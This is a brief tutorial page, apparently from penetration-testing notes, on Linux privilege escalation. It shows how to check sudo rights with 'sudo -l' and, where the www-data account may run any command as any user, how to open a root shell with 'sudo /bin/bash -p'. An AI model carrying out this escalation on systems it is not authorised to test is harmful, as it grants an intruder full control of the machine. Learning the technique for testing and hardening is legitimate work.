---
icon: terminal
---

# Sudo (ALL:ALL) - Linux Privilege Escalation

With the following command, we check the `sudo` permissions:

```bash
sudo -l 
```

<figure><img src="../../.gitbook/assets/image (2755).png" alt=""><figcaption></figcaption></figure>

If we see that `www-data` can execute any command as any user (`(ALL : ALL) ALL`), then we can run a root shell with:

```bash
sudo /bin/bash -p
```

<figure><img src="../../.gitbook/assets/image (2756).png" alt=""><figcaption></figcaption></figure>
